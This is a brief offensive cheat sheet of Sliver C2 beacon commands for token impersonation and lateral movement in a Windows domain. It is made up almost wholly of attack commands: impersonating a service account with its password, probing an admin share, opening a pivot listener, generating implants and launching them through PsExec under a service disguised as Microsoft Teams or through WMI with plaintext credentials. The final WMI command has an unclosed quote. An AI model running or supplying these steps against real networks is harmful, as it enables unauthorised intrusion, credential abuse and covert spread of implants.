# Token Impersonation

### 1) Impersonate target service or user account

```
sliver (BEACON) > make-token -u SVC_ACCOUNT -d domain.local -p PASSWORD
```

Revert back to previous token (After you are done)

```
sliver (BEACON) > rev2self
```

Test access

```
sliver (BEACON) > ls //srv.domain.local/c$
```

### 2) Create a pivot listener

TCP

```
sliver (BEACON) > pivots tcp --bind INTERNAL_IP
```

### 3) Create an implant

PsExec

```
sliver (BEACON) > generate --format service -i INTERNAL_IP:PORT --skip-symbols -N psexec-pivot
```

WMI

```
sliver (BEACON) > generate -i INTERNAL_IP:PORT --skip-symbols -N wmicpivot
```

### 4) Run the implant

PsExec

```
sliver (BEACON) > psexec --custom-exe /home/user/psexec-pivot.exe --service-name Teams --service-description MicrosoftTeams srv.domain.local
```

WMI

```
sliver (BEACON) > execute -o wmic /node:INTERNAL_IP /user:SVC_ACCOUNT /password:PASSWORD process call create "C:\\windows\tasks\\wmicpivot.exe
```
